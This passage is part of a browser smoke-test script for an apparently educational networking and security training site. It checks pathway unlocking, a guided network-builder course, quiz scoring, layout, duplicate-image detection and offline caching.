      await page.evaluate(() => document.querySelector("#ag-carry")?.click());
      await page.waitForSelector("#ag-desk:not([hidden])", { timeout: 10000 });
      const again = [await page.$$eval("#ag-queue button.ag-qitem.closed", l => l.length), await page.textContent("#ag-clock")];
      if (again[0] !== closed || again[1] !== clock) problems.push(`work shift-01: resumed at ${again} not ${closed},${clock}`);
    }
    if (await page.evaluate(() => { const q = [...document.querySelectorAll("#ag-queue button.ag-qitem")]; return q.length > 0 && q.every(b => b.classList.contains("closed")); })) break;
  }
  if (!(await page.$("#ag-handform"))) { problems.push("work shift-01: handover form never appeared"); await page.close(); return; }
  await page.evaluate(() => { document.querySelector("#ag-hfill")?.click(); document.querySelector("#ag-handform")?.requestSubmit(); });
  await page.waitForSelector("#ag-debrief:not([hidden])", { timeout: 5000 }).catch(() => problems.push("work shift-01: no debrief after handover"));
  if (!/Clocked out/.test(await page.evaluate(() => document.querySelector("#ag-d-h")?.innerText || ""))) problems.push("work shift-01: debrief didn't render");
  if (!(await page.evaluate(() => !!document.querySelector("#ag-debrief .ag-job .job-roles a[href^='#path-']")))) problems.push("work shift-01: debrief has no On the job links");
  if (await page.evaluate(() => localStorage.getItem("pn-shift:shift-01"))) problems.push("work shift-01: the part-way save outlived the finished shift");
  await overflow(page, "work shift-01");
  await page.close();
});

// Network Engineer is a guided career journey: the opening lesson is available, later stops stay closed,
// and finishing that lesson opens the Network Builder as the next practical step.
await journey("Network Engineer pathway opens one connected stop at a time", async () => {
  const page = await open("#path-network-engineer", 1280, "dark", null);
  const rows = page.locator(".steps > li");
  if (await rows.count() !== 23) problems.push(`Network Engineer: expected 23 stops, found ${await rows.count()}`);
  if (!(await rows.nth(0).locator('a[href="#lesson-networking"]').count())) problems.push("Network Engineer: the first stop is not the networking introduction");
  if (await rows.nth(1).locator("a").count()) problems.push("Network Engineer: Network Builder opened before the first lesson was completed");
  await page.close();
  const started = { xp: 0, done: { networking: "2026-12-01" }, labs: {}, missions: {}, agency: {}, paths: {} };
  const next = await open("#path-network-engineer", 390, "light", started);
  if (!(await next.locator('.steps > li').nth(1).locator('a[href="#lab-network-builder"]').count())) problems.push("Network Engineer: completing the introduction did not open Network Builder");
  if (await next.locator('.steps > li').nth(2).locator("a").count()) problems.push("Network Engineer: later practical work opened before Network Builder was complete");
  await overflow(next, "Network Engineer pathway @390");
  await next.close();
});

// The guided Network Builder course, rather than optional Free build goals, completes the pathway's second stop.
await journey("Network Engineer guided course unlocks the next chapter", async () => {
  const started = { xp: 0, done: { networking: "2026-12-01" }, labs: {}, missions: {}, agency: {}, paths: {} };
  const page = await open("#path-network-engineer", 1280, "dark", started);
  await page.evaluate(() => { for (const k of ["pn-nb-course-v2", "pn-nb-course-complete-v2", "pn-netbuilder", "pn-nb-mode"]) localStorage.removeItem(k); });
  await page.locator('.steps > li').nth(1).locator('a[href="#lab-network-builder"]').click();
  await page.waitForSelector('#nb-course [data-c="do"]', { timeout: 15000 });
  for (let i = 0; i < 40; i++) {
    if (await page.locator("#nb-course").innerText().then(t => t.includes("Course finished"))) break;
    await page.locator('#nb-course [data-c="do"]').click();
    await page.waitForSelector('#nb-course [data-c="next"]', { timeout: 5000 });
    await page.locator('#nb-course [data-c="next"]').click();
  }
  if (!(await page.locator("#nb-course").innerText()).includes("Course finished")) problems.push("Network Engineer: guided Network Builder course did not finish");
  if (await page.evaluate(() => localStorage.getItem("pn-nb-course-complete-v2")) !== "1") problems.push("Network Engineer: finishing the guided course did not save its completion marker");
  await page.locator('#nb-svg [data-node="S1"]').click();
  await page.locator('#nb-side [data-tab="console"]').click();
  if (!(await page.locator("#nb-out").innerText()).includes("Mac Address Table")) problems.push("Network Builder: the guided MAC-learning step did not show the switch MAC table in the CLI");
  await page.locator('#nb-svg [data-node="PC1"]').click();
  await page.locator('#nb-side [data-tab="console"]').click();
  if (!(await page.locator("#nb-out").innerText()).includes("192.168.1.20")) problems.push("Network Builder: the guided ARP-cache step did not show PC2's local IP-to-MAC mapping");
  const back = page.locator('#nb-course a.btn[href="#path-network-engineer"]');
  if (!(await back.count())) problems.push("Network Builder: course completion does not offer a direct return to the Network Engineer pathway");
  else await back.click();
  await page.waitForFunction(() => location.hash === "#path-network-engineer");
  await page.waitForSelector('.steps[data-trail="network-engineer"]');
  if (!(await page.locator('.steps[data-trail="network-engineer"] > li').nth(2).locator('a[href="#lab-cable-wiring"]').count())) problems.push("Network Engineer: completing the guided course did not unlock cable practice");
  await page.close();
});

// 4. "Learn the basics" puts you on a route: the bar shows the stop, going deeper keeps it, and Next stop moves along it.
await journey("route", async () => {
  const page = await open("", 390, "dark");
  await page.click(".start-card >> nth=0");   // a role card on the home page opens that path's ladder
  await page.waitForTimeout(400);
  await page.click(".steps a >> nth=0");       // start the route at the ladder's first stop
  await page.waitForTimeout(400);
  const bar = async () => page.evaluate(() => { const t = document.getElementById("trail"); return t && !t.hidden ? t.innerText.replace(/\s+/g, " ") : ""; });
  if (!/Stop 1 of \d+/.test(await bar())) problems.push(`route: no route bar on the first stop (${await bar() || "hidden"})`);
  // Going deeper on the stop's topic (its next stage) keeps you at that stop, not on a side trip.
  if (await page.evaluate(() => { const n = document.querySelector("main .loopwrap a.loop-node"); if (n) n.click(); return !!n; })) {
    await page.waitForTimeout(800);
    if (!/going deeper.*Stop 1 of \d+/i.test(await bar())) problems.push(`route: going deeper lost the stop (${await bar() || "hidden"})`);
    if (!(await page.$("main .loop-node.here"))) problems.push("route: the topic steps don't show where you are");
    await page.goBack(); await page.waitForTimeout(400);
  }
  await page.click("#trail .trail-nav .btn.brand");
  await page.waitForTimeout(300);
  if (!/Stop 2 of \d+/.test(await bar())) problems.push(`route: Next stop didn't reach stop 2 (${await bar() || "hidden"})`);
  await page.close();
});

// 5. A PBQ answered by hand: choose every answer in its selects, check, see 100%, and find the best score saved on the
// exam page. Then a firewall PBQ built rule by rule. Grading is unit-tested; this checks the page's wiring drives it.
await journey("PBQ answered by hand", async () => {
  const page = await open("#pbq-np-pbq-ports", 390, "light");
  await page.waitForSelector(".pbq-match select");
  const answers = await page.evaluate(() => Object.fromEntries(DATA.certs.find(c => c.id === "network-plus").pbqs.find(q => q.id === "np-pbq-ports").items.map(i => [i.id, i.answer])));
  for (const [id, a] of Object.entries(answers)) await page.selectOption(`select[data-id="${id}"]`, a);
  await page.click('[data-act="check"]');
  if (!/8 of 8 parts right \(100%\)/.test(await page.textContent(".pbq-score"))) problems.push("PBQ: answering every item right didn't score 100%");
  await page.goto(base + "#cert-network-plus"); await page.waitForSelector(".pbq-panel");
  if (!/best 100%/i.test(await page.locator(".pbq-panel").textContent())) problems.push("PBQ: the best score wasn't saved to the exam page");
  await page.goto(base + "#pbq-sp-pbq-firewall"); await page.waitForSelector('select[data-r="0"][data-f="action"]');
  const rules = [["allow", "tcp", "any", "10.0.0.5", "443"], ["allow", "tcp", "10.0.5.0/24", "10.0.0.5", "22"], ["deny", "any", "any", "any", "any"]];
  for (const [k, r] of rules.entries()) for (const [j, f] of ["action", "proto", "src", "dst", "port"].entries()) await page.selectOption(`select[data-r="${k}"][data-f="${f}"]`, r[j]);
  await page.click('[data-act="check"]');
  if (!/9 of 9 parts right/.test(await page.textContent(".pbq-score"))) problems.push("PBQ: a correct firewall rule set didn't score 9 of 9");
  await overflow(page, "#pbq-sp-pbq-firewall @390");
  await page.close();
});

// Wide screens: the Agency page (view-wide) is centred, not pushed right (it was, by double centring, above ~1600 px).
await journey("agency on a wide screen", async () => {
  const page = await open("#agency-shift-01", 1920, "dark");
  await page.waitForSelector("#agency-root");
  const r = await page.evaluate(() => { const b = document.querySelector("#agency-root").getBoundingClientRect(), m = document.querySelector("main").getBoundingClientRect(); return { left: Math.round(b.left - m.left), right: Math.round(m.right - b.right) }; });
  if (Math.abs(r.left - r.right) > 4) problems.push(`agency on a wide screen: not centred (${r.left} px left, ${r.right} px right)`);
  await page.close();
});

// Card pictures must look different, not just have different names: two re-encoded copies of one picture slipped
// through once (cia-triad and cia-which-pillar). The browser decodes each card and compares a 16 x 16 difference hash:
// a re-encoded copy scores 0 of 256, the closest genuinely different cards (16 Nov) about 22.
await journey("no two card pictures are the same image", async () => {
  const page = await browser.newPage(); await page.goto(base);
  const files = readdirSync(new URL("../site/img/cards/", import.meta.url)).filter(f => f.endsWith(".webp"));
  await page.waitForLoadState("networkidle");
  const hashes = [];
  for (const f of files) hashes.push(await page.evaluate(async f => {
    const img = new Image(); img.src = "img/cards/" + f;
    try { await img.decode(); } catch (e) { return [f, null]; }
    const c = document.createElement("canvas"); c.width = 17; c.height = 16; const x = c.getContext("2d"); x.drawImage(img, 0, 0, 17, 16);
    const d = x.getImageData(0, 0, 17, 16).data, g = i => d[i * 4] * 0.3 + d[i * 4 + 1] * 0.59 + d[i * 4 + 2] * 0.11;
    let bits = ""; for (let r = 0; r < 16; r++) for (let k = 0; k < 16; k++) bits += g(r * 17 + k) > g(r * 17 + k + 1) ? "1" : "0";
    return [f, bits];
  }, f));
  const broken = hashes.filter(h => !h[1]).map(h => h[0]);
  if (broken.length) problems.push(`card pictures that won't load: ${broken.join(", ")}`);
  const ok = hashes.filter(h => h[1]);
  for (let i = 0; i < ok.length; i++) for (let j = i + 1; j < ok.length; j++) {
    let dist = 0; for (let k = 0; k < 256; k++) dist += ok[i][1][k] !== ok[j][1][k];
    if (dist <= 8) problems.push(`card pictures look identical: ${ok[i][0]} and ${ok[j][0]}`);
  }
  await page.close();
});

// Offline: after one online visit the service worker (static/sw.js) serves the page and a lesson with no connection.
await journey("works offline after a visit", async () => {
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 900 }, reducedMotion: "reduce" }), page = await ctx.newPage();
  await page.goto(base); await page.evaluate(() => localStorage.setItem("pn-hello", "1"));
  await page.evaluate(() => navigator.serviceWorker.ready);
  // The stylesheet is a linked file (5 Dec, audit A3), stored when the worker installs: it must be there before the reload.
  await page.waitForFunction(async () => !!(await caches.match(document.querySelector('link[href^="site."]')?.href || "-")), null, { timeout: 10000 })
    .catch(() => problems.push("offline: the stylesheet wasn't stored when the worker installed"));
  await page.reload();
  await page.goto(base + "#lesson-malware"); await page.waitForSelector(".sc-spot");  // the photo scene, and its image
  await page.waitForFunction(() => document.querySelector(".sc-photo img")?.complete);
  // The worker stores its copy after the image has loaded: wait until it's really in the cache (CI is slower).
  await page.waitForFunction(async () => !!(await caches.match(document.querySelector(".sc-photo img").currentSrc, { ignoreSearch: true })), null, { timeout: 10000 })
    .catch(() => problems.push("offline: the lesson's photo was never stored in the cache"));
  await ctx.setOffline(true); await page.reload();
  await page.waitForSelector(".sc-spot", { timeout: 8000 });
  // As online: give the image time to finish loading (from the cache) before measuring it. CI's slower runner measured too
  // early on 19 Nov and reported a photo that was cached and loading fine.
  await page.waitForFunction(() => document.querySelector(".sc-photo img")?.complete, null, { timeout: 8000 }).catch(() => {});
  if (!(await page.evaluate(() => document.querySelector(".sc-photo img")?.naturalWidth))) problems.push("offline: the lesson's photo didn't load from the cache");
  if (!/Malware/i.test(await page.locator("h1").first().textContent())) problems.push("offline: the lesson didn't load from the cache");
  if (!(await page.evaluate(() => [...document.styleSheets].some(sh => /\/site\.[0-9a-f]{10}\.css$/.test(sh.href || "") && sh.cssRules.length > 100))))
    problems.push("offline: the page lost its stylesheet");
  await ctx.close();
});

await browser.close(); server.close();
if (problems.length) { console.error(problems.join("\n")); console.error(`\n${problems.length} problem(s)`); process.exit(1); }
console.log(`Smoke test passed: ${ROUTES.length} routes at desktop and phone, signature features on ${Object.keys(SIGNATURE).length} pages, a lab, a shadowed shift, a route, two PBQs and offline.`);
